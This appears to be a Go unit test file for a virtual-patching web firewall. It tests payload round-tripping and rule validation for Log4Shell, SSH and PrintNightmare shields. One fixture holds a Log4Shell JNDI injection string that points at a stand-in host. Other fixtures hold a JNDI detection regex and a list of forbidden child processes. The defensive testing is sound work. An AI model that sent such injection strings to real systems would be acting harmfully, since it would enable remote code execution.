package common

import (
	"strings"
	"testing"
)

func TestVirtualPatchPayloadRoundTrip(t *testing.T) {
	in := VirtualPatchEventPayload{
		RuleID:         "vp-cve-2021-44228-log4shell",
		CVEID:          "CVE-2021-44228",
		RuleName:       "Log4Shell JNDI Shield",
		Layer:          "http_waf",
		ActionTaken:    "blocked",
		Severity:       "critical",
		ClientIP:       "203.0.113.42",
		Method:         "GET",
		Path:           "/api/login",
		PatternID:      "jndi-lookup",
		MatchedSnippet: "${jndi:ldap://evil.test/a}",
		Upstream:       "http://127.0.0.1:8080",
		Timestamp:      1700000000,
	}

	encoded, err := EncodeVirtualPatchPayload(in)
	if err != nil {
		t.Fatalf("EncodeVirtualPatchPayload failed: %v", err)
	}
	if !strings.HasPrefix(encoded, VirtualPatchPrefix) {
		t.Fatalf("expected prefix %q, got %q", VirtualPatchPrefix, encoded)
	}

	out, ok := DecodeVirtualPatchPayload(encoded)
	if !ok {
		t.Fatalf("DecodeVirtualPatchPayload returned ok=false")
	}
	if out.RuleID != in.RuleID || out.CVEID != in.CVEID || out.ClientIP != in.ClientIP || out.ActionTaken != in.ActionTaken {
		t.Fatalf("round-trip mismatch: got %+v, want %+v", out, in)
	}

	if _, ok := DecodeVirtualPatchPayload("beh:{}"); ok {
		t.Fatal("expected non-vpatch prefix to return false")
	}
	if _, ok := DecodeVirtualPatchPayload(VirtualPatchPrefix + `{"cve_id":"CVE-1"}`); ok {
		t.Fatal("expected payload without rule_id to return false")
	}
}

func TestValidateVirtualPatchRule(t *testing.T) {
	tests := []struct {
		name    string
		rule    VirtualPatchRule
		wantErr bool
	}{
		{
			name: "valid http waf rule",
			rule: VirtualPatchRule{
				ID:       "vp-http-1",
				Name:     "Test HTTP Shield",
				CVEID:    "CVE-2024-4577",
				Severity: "critical",
				Category: "http_waf",
				Mode:     "enforce",
				HTTPShield: &HTTPShieldConfig{
					ListenAddr:      "127.0.0.1:0",
					UpstreamAddr:    "http://127.0.0.1:8080",
					BlockStatusCode: 403,
					AllowedCIDRs:    []string{"10.0.0.0/8", "192.168.1.10"},
					Patterns: []HTTPPatternRule{
						{ID: "p1", Name: "JNDI", Target: "any", MatchType: "regex", Pattern: `\$\{jndi:`, CaseInsensitive: true},
					},
				},
			},
			wantErr: false,
		},
		{
			name: "invalid regex rejected",
			rule: VirtualPatchRule{
				ID:       "vp-bad-regex",
				Name:     "Bad Regex",
				Severity: "high",
				Category: "http_waf",
				Mode:     "detect",
				HTTPShield: &HTTPShieldConfig{
					Patterns: []HTTPPatternRule{
						{ID: "p1", Name: "Broken", Target: "uri", MatchType: "regex", Pattern: "[unclosed"},
					},
				},
			},
			wantErr: true,
		},
		{
			name: "valid network port shield",
			rule: VirtualPatchRule{
				ID:       "vp-net-1",
				Name:     "Restrict SSH",
				CVEID:    "CVE-2024-6387",
				Severity: "high",
				Category: "network_port",
				Mode:     "enforce",
				NetworkShield: &NetworkShieldConfig{
					Port:         22,
					Protocol:     "tcp",
					Direction:    "in",
					Action:       "restrict_to_cidrs",
					AllowedCIDRs: []string{"10.0.0.0/8"},
				},
			},
			wantErr: false,
		},
		{
			name: "invalid network port rejected",
			rule: VirtualPatchRule{
				ID:       "vp-net-bad",
				Name:     "Bad Port",
				Severity: "high",
				Category: "network_port",
				Mode:     "enforce",
				NetworkShield: &NetworkShieldConfig{
					Port:      70000,
					Protocol:  "tcp",
					Direction: "in",
					Action:    "block_all",
				},
			},
			wantErr: true,
		},
		{
			name: "valid runtime guard",
			rule: VirtualPatchRule{
				ID:       "vp-rt-1",
				Name:     "PrintNightmare Guard",
				CVEID:    "CVE-2021-34527",
				Severity: "critical",
				Category: "runtime_guard",
				Mode:     "enforce",
				RuntimeGuard: &RuntimeGuardConfig{
					ParentProcesses:   []string{"spoolsv.exe"},
					ForbiddenChildren: []string{"cmd.exe", "powershell.exe"},
					AutoContain:       true,
				},
			},
			wantErr: false,
		},
		{
			name: "empty runtime guard rejected",
			rule: VirtualPatchRule{
				ID:       "vp-rt-bad",
				Name:     "Empty Guard",
				Severity: "high",
				Category: "runtime_guard",
				Mode:     "detect",
				RuntimeGuard: &RuntimeGuardConfig{
					ParentProcesses: []string{"java.exe"},
				},
			},
			wantErr: true,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			err := ValidateVirtualPatchRule(tc.rule)
			if tc.wantErr && err == nil {
				t.Fatalf("expected error, got nil")
			}
			if !tc.wantErr && err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
		})
	}
}
